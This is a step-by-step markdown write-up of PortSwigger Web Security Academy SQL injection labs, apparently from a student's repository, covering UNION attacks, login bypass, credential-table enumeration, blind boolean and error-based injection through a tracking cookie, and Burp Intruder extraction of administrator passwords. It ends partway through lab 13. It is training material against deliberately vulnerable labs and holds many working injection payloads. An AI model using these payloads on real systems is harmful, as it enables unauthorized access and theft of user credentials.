# LAB - 1  
## SQL injection vulnerability in WHERE clause allowing retrieval of hidden data

  - To solve the lab, performing an **SQL injection attack** that causes the application to display one or more unreleased products.

**(a)** Clothing, shoes and accessories Page :

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/db0d520d-c9b3-4ffc-9ec9-7e324f4a54c4)

**(b)** Add to the URL : 

  - `+OR+1=1--` 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/85da8500-1cfc-4dff-8355-881aaa62354e)


***


# LAB - 2 
## SQL injection vulnerability allowing login bypass

  - To solve the lab, performing an **SQL injection attack** that logs in to the application as the `administrator` user.

**(a)** Log-IN :
  - UserName : `administrator`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/cdd5aa56-04d9-4c16-8feb-bd7976e9596c)

**(b)** Logs in to the application as the `administrator` user.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/99d37517-a17a-42bb-aa1c-42242a0b3caa)

***


# LAB - 3 
## SQL injection attack, querying the database type and version on Oracle

- Using a UNION attack to retrieve the results from an injected query.

- To solve the lab, displaying the database version string.

**(a)** First we check the number of columns by injecting null values with dual for oracle database.

  - `category=Tech Gifts'+union+select+null,null+from+dual--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/39338334-ffb9-4a5b-923c-10bfdcec7587)

**(b)** Then we give `SELECT * FROM v$version` to retreive the Oracle database info

  - `category=Tech Gifts'+union+select+null,banner+from+v$version--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1e9ec5f6-333c-410b-a1c6-56f2139b1b43)

- Trying for Another Category

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/494d7050-eec0-4d58-945c-002f270f78af)

***
# LAB - 4 
## SQL injection attack, querying the database type and version on MySQL and Microsoft

- Using a UNION attack to retrieve the results from an injected query.

- To solve the lab, displaying the database version string.

**(a)** First we have to check the number of columns and string match :

  - `category=Lifestyle+union+select+null,'a'--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0ff5ebb8-ec39-4d57-b2f2-0c7425c031f8)

**(b)** Then we give `select @@version` for MySQL and Microsoft version and `%23` for `#` to comment out.

  - category=Lifestyle'+union+select+null,@@version%23

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/73e00447-0bca-4be4-a607-7f222b5087a7)

***


# LAB - 5 
## SQL injection attack, listing the database contents on non-Oracle databases 

- About
  -  The results from the query are returned in the application's response, so we are using a UNION attack to retrieve data from other tables.
  - The application has a login function, and the database contains a table that holds usernames and passwords. 
  - We are now determining the name of this table and the columns it contains, then retrieving the contents of the table to obtain the username and password of all users.
  - To solve the lab, we are logging in as the `administrator` user.

**(a)** First we list the tables by using information_schema.tables query

  - `category=Gifts'+union+select+table_name,+null+from+information_schema.tables--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/85055690-736b-4fee-ac38-b9b5301f2cc7)

**(b)** Now we select column names from the table `users_ebdodv`

  - `category=Gifts'+union+select+column_name,+null+from+information_schema.columns+where+table_name='users_ebdodv'--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/c05b3292-5568-4d5c-90b0-a982e2e9cbdb)

**(c)** Now we get the Credentials

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/f5b43b72-eb1e-46d4-916b-ce301fe1c551)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/34dbd016-82a8-45cb-bed3-b65f2fb43d7c)

**(d)** Now we enumerate all user credentials by above info

  - `category=Pets'+union+select+username_ixiyhx,+password_eocpkk+from+users_ebdodv--`
  - We got the administrator password and logged in to solve the lab.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a47911ee-896d-4e8e-b601-c9b13cc70377)

**(e)** Now we are trying to Login as administrator with the password generated

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/3ddc3b59-ab91-46e9-8500-99b2f3dcf3e9)

  - Logged in successfully as an `administrator` : 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a1598708-eac3-465d-86d6-a4cedd7e0dd6)


***

# LAB - 6
## SQL injection attack, listing the database contents on Oracle

- About
  - The results from the query are returned in the application's response, so we are using a UNION attack to retrieve data from other tables.
  - The application has a login function, and the database contains a table that holds usernames and passwords.
  - We are determining the name of this table and the columns it contains, then retrieving the contents of the table to obtain the username and password of all users.
  - To solve the lab, logging in as the administrator user.

**(a)** First we list the tables

  - `category=Pets'+union+select+table_name,null+from+all_tables--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/7a386f8c-71c6-430f-806c-de69f2ade653)

**(b)** Then we check for users' table 
  
  - `category=Pets%27+union+select+column_name,null+from+all_tab_columns+where+table_name=%27USERS_PJXZUN%27--` 

  - Now we get the Credentials

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/2bd3431e-b28e-4cdd-989d-0776407de2dd)
![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/31b9c264-b82d-4917-ba36-8d35c92532b0)

**(c)** Now we enumerate all user credentials by above info

  - `category=Pets'+union+select+USERNAME_QEEVWD,+PASSWORD_EPOMRV+from+USERS_PJXZUN--`
  - We got the user Credentials

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1b6b7bb4-98d5-4dcc-bfd4-26a17a7e3a79)

**(e)** Now we are trying to Login as administrator with the password generated

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/6e4d7008-4fe7-4c67-8d5e-c53a7388050a)

  - Logged in successfully as an `administrator` : 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/970f6d1d-bed4-413e-bb59-85697a1049d6)


  - Logging in as `carlos` with their Credentials provided
    - Successfully logged-in as carlos.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/ffadde63-11be-4919-b3bd-58980f899e0e)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/f7164132-1f7c-4bbd-b8cc-172c9f09798f)

***



# LAB - 7 
## SQL injection UNION attack, determining the number of columns returned by the query

- About

  - This lab contains a [SQL injection](https://portswigger.net/web-security/sql-injection) vulnerability in the product category filter. 
  - Using a UNION attack to retrieve the results from an injected query.
  - To solve the lab, displaying the database version string.

- The first step of such an attack is to determine the number of columns that are being returned by the query. 

- To solve the lab, We are determining the number of columns returned by the query by performing a SQL injection UNION attack that returns an additional row containing null values.

**(a)** Category - LIFESTYLE :

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/dda20d6b-ddd0-4e7d-aa93-d18422e890e8)

**(b)** Using one and two null values will gives us Internal Server Error due to non-matching of null values with number of columns.
  - `category='Lifestyle'+union+select+null,null,.....<No of null occurences> --`
  - `category=Lifestyle+union+select+null--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/eecee6c3-8412-4411-9ad8-eba73f183f61)

**(c)** Using third null will match the number of columns : 
  - `category=Lifestyle'+union+select+null,null,null--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/07199195-4feb-4979-9888-ca8863644afb)


***


# LAB - 8 
## SQL injection UNION attack, finding a column containing text

- About
  - The results from the query is returned in the application's response, so we are using a UNION attack to retrieve data from other tables. 
  - To construct such an attack, we first need to determine the number of columns returned by the query. 
  - The lab will provide a random value that we need to make appear within the query results. 
  - To solve the lab, we are performing a [SQL injection UNION](https://portswigger.net/web-security/sql-injection/union-attacks) attack that returns an additional row containing the value provided. 
  - This technique helps us to determine which columns are compatible with string data.

  - Make the database retrieve the string: `y4d3eF`

**(a)** First we have to determine the number of columns of the category by using `NULL` values.

  - `category=Pets+union+select+null,null,null--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/21cb83dd-ee27-4c15-a6e9-702e2b11a73a)

**(b)** Then we have to check which column contains string by replacing `null` with `a` for each column

  - 1st : `category=Pets'+union+select+'a',null,null--`
    - **Internal Server Error**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/87fbef41-aa4a-43bb-b8a0-b46e35047e92)
 
  - 2nd : `category=Pets'+union+select+null,'a',null--`
    - **String**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/72cbbe58-1ef4-48e4-a86f-45d270baf11f)

  - 3rd : `category=Pets'+union+select+null,null,'a'--`
    - **Internal Server Error**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/65e18d2c-622e-4bf4-b4ac-10a1a4fd19e0)

- From the above 3, we can observe that we got the 2nd column as string. So, we replace `a` with the desired string : `y4d3eF`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e6993286-b119-4039-aa23-b7ff6d1ac624)


***


# LAB - 9 
## SQL injection UNION attack, retrieving data from other tables

- About 
  - The results from the query are returned in the application's response, so are using a UNION attack to retrieve data from other tables. 

  - The database contains a different table called users, with columns called username and password.

  - To solve the lab, we are performing a SQL injection UNION attack that retrieves all usernames and passwords, and use the information to log in as the administrator user.

**(a)** First we determine 2 number of columns by running null values and `a` for confirming that it contains 2 string values.

  - `category=Pets'+union+select+'a','a'--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/7aa04270-c781-4e30-b655-5addf082b85c)

**(b)** Then we give the username and password from users table

  - `category=Pets'+union+select+username,password+from+users--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/b03565e7-327f-4060-b9b4-057953a76a60)

**(c)**  Retrieving the user credentials.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/03543797-54d4-4dc9-9677-e48738da57fa)

**(d)** Logging in with the Credentials

- As Administrator 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/56872b3a-a24a-46b4-acc4-e87e45304946)
![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/7e5b3e7e-6cbb-42d6-b094-3dbfe28eb0d8)

- As Wiener

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/c96b65d4-5011-48dd-a0dc-79c7eeade0d2)
![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/fc688361-b628-4f8b-85c0-2e779229545b)

- As Carlos

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/b8835ad0-efef-48ee-8bbb-dce1eb46fab1)
![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/2dd80e4d-d1cb-4fee-b527-51a2bb350d9f)


> Just a Check :
>
>  - Trying with invalid Credentials.
>    - Invalid User Credentials doesn't log in.
>
> ![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d92c7e15-3369-4e35-8393-a3a4a1364938)


***


# LAB - 10
## SQL injection UNION attack, retrieving multiple values in a single column

- About
  - The results from the query are returned in the application's response, so we are using a UNION attack to retrieve data from other tables.

  - The database contains a different table called users, with columns called username and password.

  - To solve the lab, perform a SQL injection UNION attack that retrieves all usernames and passwords, and use the information to log in as the administrator user.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/abf61eab-becd-4096-b362-386cd99aaa57)

**(a)** First we have to check the number of columns :

  - `category=Pets'+union+select+null,null--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/2429433c-90e4-430f-9c52-536719951c22)

**(b)** Then we check for the string related column :

  - `category=Pets'+union+select+null,null,'a'--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/69294cde-a4aa-49bb-801c-19fa92e16a9c)


**(c)** Then we give username and password as concatenated string

  - `category=Pets+union+select+null,username||'~'||password+from+users--`
  - User credentials with `~` separator

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0bd2b492-0173-4385-a45c-fb4d55f3d549)

**(d)** Logging in with the provided credentials

  - **logged in**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/8ca1f135-208f-4bb7-a73b-c4d6aa2f20f9)
![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/b1174e7c-eb18-4a41-a18e-da65794037e4)

***


# LAB - 11
## Blind SQL injection with conditional responses

- About
 
  - The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.
  - The results of the SQL query are not returned, and no error messages are displayed. But the application includes a "Welcome back" message in the page if the query returns any rows.
  - The database contains a different table called users, with columns called username and password. 
  - We need to exploit the blind SQL injection vulnerability to find out the password of the administrator user.
  - To solve the lab, logging in as the administrator user.

- Steps For Burp Suite
  
  - Open **Burp Suite** Community Edition

  - Go to **PROXY** Tab

  - Select : **OPEN BROWSER**

  - Now, **Paste** the Link of the **Experiment** Page in the **Opened Website**

  - Go Back to **Burp Suite**, **Turn ON INTERCEPT**

  - Go to **Browser** and Select : **MY ACCOUNT**

  - Go to **Burp Suit**, Keep **forwarding** the DATA available until you get **COOKIE TRACKINGID** 

  - Once you get the **ID**, **Right Click** and Select : **SEND TO REPEATER**

- **PROXY TAB**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/c0a9b487-901c-4362-9c43-72bdc987a6aa)

- **REPEATER TAB**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/77b44f1b-bb4f-40ec-b6fb-286e4ef07a7e)

**(a)** Perform SQL injection in place of Cookie TrackingID and Search for Welcome Back Message

  - Type `TrackingId=xyz' AND '1'='1` and Click on **SEND**
  
  - **Welcome Back** Message **appears**... 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/5f068bdd-0805-46c2-b06a-798217a3bd2b)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/7d6a4e82-8cc2-4d0e-938b-88c2f05bdc27)

  - Type `TrackingId=xyz' AND '1'='2` and Click on **SEND**
  
  - **Welcome Back** Message **Disappears**... 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/3a07588a-454a-4bcd-81ef-060b9401cd37)

**(b)** Check whether there is a TABLE named USERS

  - Type `TrackingId=xyz' AND (SELECT 'a' FROM users LIMIT 1)='a` and Click on **SEND**
  
  - **Welcome Back** Message **appears**... **USERS Table Exists**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/11924c0b-b21a-430f-a11c-6640bfc9aef1)

**(c)** Check whether there is a USER called ADMINISTRATOR

  - Type `TrackingId=xyz'+union+select+'a'+from+users+where+username='administrator'--` and Click on **SEND**
  
  - **Welcome Back** Message **appears**... **USER called ADMINISTRATOR Exists**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/df650446-263a-4457-b99e-077553f8f0f5)

**(d)** Determining how many characters are in the password of the administrator user

  - Type `TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a` and Click on **SEND**

  - `TrackingId=x'+union+select+'a'+from+users+where+username='administrator'+and+length(password)>1--`

    `TrackingId=x'+union+select+'a'+from+users+where+username='administrator'+and+length(password)>2--`

    `TrackingId=x'+union+select+'a'+from+users+where+username='administrator'+and+length(password)>3--`

    `.`
    `.`
    `.`

- **19th** Trial

  - Welcome back is still appearing 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a918d6a7-af8c-46ef-8a73-63289f4cbec9)

- **20th** Trial

  - The **WELCOME BACK** message **Disappears**

  - This condition should be true, confirming that the password is greater than **1** character in length.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/23d4a4fb-885d-4f62-baa4-092cbfaa5ac5)


**(e)** Send to **INRTUDER**

  - Add : §

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/105aa108-c8b0-4ed5-82f4-378b0b7602f8)

**(f)** Check for **Password** length by running **Numbers** Payload

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/10695891-1bc4-45b7-bb18-806f989c321e)

**(g)** Grep-Match : Add - Welcome Back

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/c7ee8320-ac6d-4c01-b857-0dc94210213f)

**(h)** Start **ATTACK**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/3dc6583d-a2c3-4172-bc1e-1bdc19bcf404)


**(i)** Guessing **Administrator** **Password**

- Add the following

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/562282cf-b100-465a-a334-86d4b47e8747)

> 1st Character of the PASSWORD : **z**
 
![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a80f8e6e-8848-44b3-952a-f92272955865)

- Change the Code to SUBSTRING(password,2,1) for the 2nd Character

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/4edbbb00-04c7-4038-8159-562522337afe)

> 2nd Character of the PASSWORD : **k**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a636ebd8-032f-4963-9082-4a5ebb4794d4)

> 3rd Character of the PASSWORD : **0**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/6e472249-07a5-438d-8d18-f7c00e9baaab)

> 4th Character of the PASSWORD : **i**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/9d3f4e02-85c9-455c-a83d-401a7473f83f)

> 5th Character of the PASSWORD : **1**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e88b0885-47bd-4f90-848f-99d2edf2c21e)

> 6th Character of the PASSWORD : **d**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/3ce85048-fdf2-4124-8656-8e33f636be83)

> 7th Character of the PASSWORD : **r**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/138f6c0b-27a3-430a-838b-a82a3757bf18)

> 8th Character of the PASSWORD : **q**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a3cf04e7-b806-4e6e-bacd-c3d4964e90f9)

> 9th Character of the PASSWORD : **x**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/3ce21dd2-69a0-48ca-b0c8-2dd18f6fde65)

> 10th Character of the PASSWORD : **o**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/2bc8f726-696b-41f4-acaa-570f6a573871)

> 11th Character of the PASSWORD : **w**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/cfbe6cbe-cd02-479b-9676-4989b4c68aed)

> 12th Character of the PASSWORD : **n**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/402ced60-d7da-466e-80eb-68cacba8efe6)

> 13th Character of the PASSWORD : **3**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e1addeae-6f61-4214-844f-500639bc30a2)

> 14th Character of the PASSWORD : **s**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/65fcd7c1-5c6e-49f9-b67e-e49e3ac176f0)

> 15th Character of the PASSWORD : **t**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/4faf3cbf-c492-4660-a72c-2dc3b9472451)

> 16th Character of the PASSWORD : **u**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a9be86d9-3019-4df6-ae6d-a3b9a4aa6bfb)

> 17th Character of the PASSWORD : **a**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/cc713587-bf88-43c5-a346-cab0fcec67a8)

> 18th Character of the PASSWORD : **8**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/37cb0605-7cb6-4230-a90d-e614da477ea9)

> 19th Character of the PASSWORD : **3**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/739ebd1f-db54-4ded-ad5b-ef8ca4461b2b)

> 20th Character of the PASSWORD : **2**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d900203d-f78e-42a8-88db-2bf74df28085)

- PASSWORD FORMED : **zk0i1drqxown3stua832**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/66bb21ed-9d59-44c4-9bd7-40dc6e63b52e)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e77859b3-d0d3-407c-9dc9-d20da354dae1)


***


# LAB - 12
## Blind SQL injection with conditional errors

- About
 
  - The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.
  - The results of the SQL query are not returned, and the application does not respond any differently based on whether the query returns any rows. 
  - If the SQL query causes an error, then the application returns a custom error message.
  - The database contains a different table called users, with columns called username and password. 
  - We are exploiting the blind SQL injection vulnerability to find out the password of the administrator user.
  - To solve the lab, log in as the administrator user.

- **PROXY TAB**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/186d836f-cae0-44bc-94ac-1f950cad75b5)

- **REPEATER TAB**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/5a0a1d09-dc4b-44d6-a047-cdc04c7b491d)

**(a)** Appending a single quotation mark to the **TrackingID**
  
- `TrackingId=xyz'`

>  Internal Server Error

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/ed0a5d97-d73e-499a-8a11-d0d94fffdde1)

**(b)** Appending a single quotation mark to the **TrackingID**
  
- `TrackingId=xyz''`

>  HTTP/2 200 OK

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/dc57db2d-db68-41a9-bf9f-b173d82a3928)

**(c)** Appending `'||(SELECT '')||'` to the **TrackingID**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/53fb6010-ebc3-4840-baa5-fc36211a3cc7)

**(d)** Appending `'||(SELECT '' FROM dual)||'` to the **TrackingID**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d81ca5bc-453a-454b-9e06-b0629137a127)

> As we no longer receive an error, this indicates that the target is probably using an _**Oracle database**_, which requires all **SELECT** statements to explicitly specify a table name.

**(e)** Try querying a non-existent table name:

> This time, an error is returned. This behavior strongly suggests that your injection is being processed as a SQL query by the back-end.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/6d6f0f60-80ec-42cc-9b93-b4a94e32adc8)

**(f)** Try querying an existent table name:

> As this query does not return an error, we can infer that this table does exist. 

> Note that the `WHERE ROWNUM = 1` condition is important here to prevent the query from returning more than one row, which would break our concatenation.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/4842324b-4949-4440-9517-d5b5515a9b49)

**(g)** You can also exploit this behavior to test conditions.

> Error Message is Received

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/fb646a80-5add-45f6-9be5-7f4a5d601166)

**(h)** You can trigger an error conditionally on the truth of a specific condition.

> Error Disappears

> The `CASE` statement tests a condition and evaluates to one expression if the condition is `true`, and another expression if the condition is false. The former expression contains a divide-by-zero, which causes an error. In this case, the two payloads test the conditions `1=1` and `1=2`, and an error is received when the condition is `true`.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/004258dc-3cdf-4a92-a78d-5c2391a6994f)

**(i)** Testing whether specific entries exist in a table 

- `TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`
- User : Administrator

> Verifying that the condition is **true** (**the error is received**), confirming that there is a **user** called `administrator`.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d5332455-e6f9-4aee-a933-5a384ce1bb27)


**(j)** Characters in the Password of `administrator` user

- `TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN to_char(1/0) ELSE '' END FROM users WHERE username='administrator')||'`

> We get the **Error** --> So that means the **password** is **greater** than **1 character** in **length**.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/f71d686f-67bd-4ffc-bb76-328a839a75ec)

> Giving : **19**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/3efe1adb-444e-4721-b052-efdb7b6e7439)

> Giving : **20**

> When the condition stops being true (i.e. when the **error disappears**), we have determined the length of the password, which is in fact 20 characters long.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/3e7f324a-8d28-4a97-b7a1-193df2dcfc77)


**(k)** Length via Intruder

  - Payload Positions

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/83861984-1e04-479b-aa24-0daa068dbbab)

  - Payload Cofigurations

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/5324126f-7249-4fea-9b88-4135af79fee0)

  - Starting Attack

> Here we can see it is 20 in length.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/4f41cc54-2946-4b61-b1d7-4f25477e9b12)


**(l)** Finding Password 

- `TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1da5fd40-9eb8-445f-ab4d-efc80cf03aeb)

- Payload Configuration

> Add `a-z` and `0-9`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/2c951cce-5c00-4563-a0dd-04851b17612e)

- Start Attack to find all the Characters

> 1st Character : **l**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/4e8b1d22-af1d-4a17-80e0-e777b43e7966)

> 2nd Character : **5**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/397aa9ed-863b-43e6-a144-e262d6220f1b)

> 3rd Character : **9**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/23321d0c-693a-43fe-9e4e-91ee20b30a09)

> 4th Character : **c**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/2417278d-6bfc-4f6c-9c22-921e7c1c9acd)

> 5th Character : **7**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/fa98afa1-0a97-4aba-a512-91a30519af52)

> 6th Character : **y**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1af56099-c28e-4a4e-b2eb-f1b96e1505f6)

> 7th Character : **h**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d8ba5509-4792-4c49-a540-15b2a1a675e7)

> 8th Character : **4**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/162f2ef1-d7eb-42aa-802a-8414cc320b13)

> 9th Character : **w**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/cdd2b04c-71e1-448f-9c5a-b5fd019d6d3e)

> 10th Character : **t**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e17b6df3-dd0a-4423-9f34-5fa7d6f4b501)

> 11th Character : **o**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/4847bbfa-90eb-41ad-b4d5-c8725f1021f8)

> 12th Character : **5**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/2328ac11-efbb-4ee1-a957-9904fbf54918)

> 13th Character : **l**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/41de0aa6-dc39-477f-a8bb-0bba3c709730)

> 14th Character : **3**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/5cbb9cdf-fb10-480a-aacd-41a5bccc466d)

> 15th Character : **7**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0a8a5648-8d0c-4151-899e-01b94d1b88bb)

> 16th Character : **s**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/71b27677-112a-409d-9856-de05ba11b75e)

> 17th Character : **v**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/299300e7-4a3e-45c6-a1d0-b454117851f5)

> 18th Character : **x**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/745d4949-deff-48f7-9a1e-5d0f00494463)

> 19th Character : **0**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/cb358b6e-a8aa-4a36-bbb7-1671eb429f02)

> 20th Character : **6**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/6aa07ab3-5556-4442-98c3-fd0f1be26071)


- PASSWORD FORMED : **l59c7yh4wto5l37svx06**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/ef9be28a-b2d2-4f9c-801f-93a5d5f74d41)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0c4169eb-2b22-4ecf-8f97-7f6afc465fe0)


***


# LAB - 13
## Visible error-based SQL injection

- About
 
  - The application uses a tracking cookie for analytics and performs a SQL query containing the value of the submitted cookie. 
  - The results of the SQL query are not returned.
  - The database contains a different table called users, with columns called username and password.
  - To solve the lab, we are finding a way to leak the password for the administrator user, then log in to their account.

**(a)**  TrackingID 

 - **Proxy > HTTP history** tab and find a `GET /` request that contains a **TrackingId** cookie.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1fa7abb4-e208-4116-81be-7b8bf633b922)

**(b)** Adapt the query to include a generic `SELECT` subquery and cast the returned value to an int data type :

> Send the request. 

> Observe that we now get a different error saying that an AND condition must be a Boolean expression.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1959ab9d-860c-43ff-9ec2-3a820e3cd406)

**(c)** Modify the condition accordingly

> Send the request. Confirm that you no longer receive an error. This suggests that this is a valid query again.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/24d9868a-13bf-443c-8f7c-69b754214576)

**(d)** Adapt your generic SELECT statement so that it retrieves usernames from the database :

> Observe that you receive the initial error message again. 

> Notice that your query now appears to be truncated due to a character limit. As a result, the comment characters you added to fix up the query aren't included.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/cdc0aee9-0ebb-4788-958a-716ea52e1a0e)

**(e)** Delete the original value of the TrackingId cookie to free up some additional characters. Resend the request.

> Notice that you receive a new error message, which appears to be generated by the database. 

